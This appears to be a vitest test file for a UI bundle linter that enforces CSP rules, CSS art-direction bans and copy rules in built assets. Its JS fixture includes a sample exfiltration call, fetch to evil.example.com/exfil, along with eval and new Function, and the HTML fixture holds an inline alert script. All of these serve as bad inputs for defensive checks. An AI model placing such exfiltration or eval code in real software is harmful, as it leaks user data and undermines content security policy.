/**
 * UI Dist CSP, "Drawing Set" Art Direction (`UI-D1`), and Gzip Bundle Budget Gate Tests (`UI-D8`).
 */
import { describe, expect, it } from 'vitest';
import {
  auditUiDist,
  lintCssContent,
  lintDistJsContent,
  lintHtmlContent,
} from '../../tools/check-ui-dist';
import { auditCopy, lintCopyText, lintRequiredSavingsBaseline } from '../../tools/copy-lint';

describe('UI-D1 / UI-D8: check-ui-dist CSP, Art Direction & Budget Gate', () => {
  it('catches inline <style>, inline style="", inline <script>, absolute paths, and external URLs in HTML', () => {
    const badHtml = `<!doctype html><html><head>
      <style>body{color:red}</style>
      <link rel="stylesheet" href="/abs.css" />
      <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter" />
    </head><body>
      <div style="width:220px">x</div>
      <script>alert(1)</script>
      <script src="/abs.js"></script>
    </body></html>`;
    const errs = lintHtmlContent(badHtml, 'dist/index.html');
    expect(errs.some((e) => e.includes('<style>'))).toBe(true);
    expect(errs.some((e) => e.includes('style='))).toBe(true);
    expect(errs.some((e) => e.includes('inline <script>'))).toBe(true);
    expect(errs.some((e) => e.includes('relative "./"'))).toBe(true);
    expect(errs.some((e) => e.includes('fonts.googleapis.com'))).toBe(true);
  });

  it('catches banned Carbon Sheet CSS (glass, shadows, gradients, uppercase, infinite, vh, non-allowlisted --hs-optimal & raw cyan hex) and external font URLs (UI-D1, UI-V2-02)', () => {
    const badCss = `
      .hud { backdrop-filter: blur(12px); box-shadow: 0 4px 12px #000; text-shadow: 0 0 8px cyan; max-height: 90vh; }
      .hero { background: linear-gradient(90deg, #000, #111); text-transform: uppercase; }
      .spin { animation: hs-spin 1s linear infinite; }
      .hs-tab { color: var(--hs-optimal); }
      .hs-bad-hex { border-color: #56D4F5; }
      @font-face { src: url("https://cdn.example.com/plex.woff2"); }
    `;
    const errs = lintCssContent(badCss, 'static/rack-wall/dist/styles.css');
    expect(errs.some((e) => e.includes('backdrop-filter'))).toBe(true);
    expect(errs.some((e) => e.includes('box-shadow'))).toBe(true);
    expect(errs.some((e) => e.includes('text-shadow'))).toBe(true);
    expect(errs.some((e) => e.includes('vh'))).toBe(true);
    expect(errs.some((e) => e.includes('linear-gradient'))).toBe(true);
    expect(errs.some((e) => e.includes('text-transform: uppercase'))).toBe(true);
    expect(errs.some((e) => e.includes('infinite'))).toBe(true);
    expect(errs.some((e) => e.includes('--hs-optimal'))).toBe(true);
    expect(errs.some((e) => e.includes('certified cyan hex'))).toBe(true);
    expect(errs.some((e) => e.includes('cdn.example.com'))).toBe(true);
  });

  it('enforces §6.12 optimal adjacency rule and required baseline/assets copy in copy-lint (UI-V2-12, B8)', () => {
    const leaked = lintCopyText('<button>Plan optimal wave</button>', 'static/rack-wall/src/tabs/McpCaptainTab.tsx');
    expect(leaked.some((v) => v.includes('"optimal"'))).toBe(true);

    const leakedTs = lintCopyText("export const LABEL = 'Plan optimal wave';", 'static/shared/labels.ts');
    expect(leakedTs.some((v) => v.includes('"optimal"'))).toBe(true);

    const allowed = lintCopyText('<span>Optimal ✓ Dual certificate verified</span>', 'static/rack-wall/src/command/SolvePlanDrawer.tsx');
    expect(allowed).toEqual([]);

    const missingBaseline = lintRequiredSavingsBaseline('<div>Saves $1,200</div>', 'static/rack-wall/src/tabs/WavesTab.tsx');
    expect(missingBaseline.length).toBe(1);
    expect(missingBaseline[0]).toContain('GREEDY_BASELINE_LABEL');

    const repoCopy = auditCopy(process.cwd());
    expect(repoCopy.violations).toEqual([]);
    expect(repoCopy.ok).toBe(true);
  });

  it('catches eval(), new Function(), blob: URIs, and external URLs in bundled JS (UI-D8)', () => {
    const badJs = `
      const f = new Function("return 1");
      eval("1+1");
      const w = new Worker("blob:https://example.com/abc");
      fetch("https://evil.example.com/exfil");
    `;
    const errs = lintDistJsContent(badJs, 'static/rack-wall/dist/app.js');
    expect(errs.some((e) => e.includes('eval()'))).toBe(true);
    expect(errs.some((e) => e.includes('new Function()'))).toBe(true);
    expect(errs.some((e) => e.includes('blob:'))).toBe(true);
    expect(errs.some((e) => e.includes('evil.example.com'))).toBe(true);
  });

  it('passes cleanly on the real built static/*/dist bundles and executes zero Function() eval probes on cold import', async () => {
    const res = auditUiDist(process.cwd());
    expect(res.violations).toEqual([]);
    expect(res.ok).toBe(true);
    expect(res.filesChecked).toBeGreaterThanOrEqual(4);

    // Cold-start runtime CSP proof: importing the REAL built zod-jitless + global-page + lazy-proof-card
    // chunks must NEVER invoke `Function(...)` (zero `script-src: eval` violations under strict Forge CSP).
    const fs = await import('node:fs');
    const path = await import('node:path');
    const { pathToFileURL } = await import('node:url');
    const assetsDir = path.join(process.cwd(), 'static', 'rack-wall', 'dist', 'assets');
    const files = fs.readdirSync(assetsDir);
    const zodChunk = files.find((f) => f.startsWith('zod-jitless-') && f.endsWith('.js'));
    const globalChunk = files.find((f) => f.startsWith('global-page-') && f.endsWith('.js'));
    expect(zodChunk).toBeTruthy();
    expect(globalChunk).toBeTruthy();

    const OrigFunction = globalThis.Function;
    let fnCalls = 0;
    const TrappedFunction = new Proxy(OrigFunction, {
      apply(target, thisArg, argArray) {
        fnCalls++;
        return Reflect.apply(target, thisArg, argArray);
      },
      construct(target, argArray, newTarget) {
        fnCalls++;
        return Reflect.construct(target, argArray, newTarget);
      },
    });
    (globalThis as unknown as { Function: FunctionConstructor }).Function = TrappedFunction;
    try {
      await import(pathToFileURL(path.join(assetsDir, zodChunk!)).href + '?cspCheck=1');
      await import(pathToFileURL(path.join(assetsDir, globalChunk!)).href + '?cspCheck=1');
    } finally {
      (globalThis as unknown as { Function: FunctionConstructor }).Function = OrigFunction;
    }
    expect(fnCalls).toBe(0);
  });
});
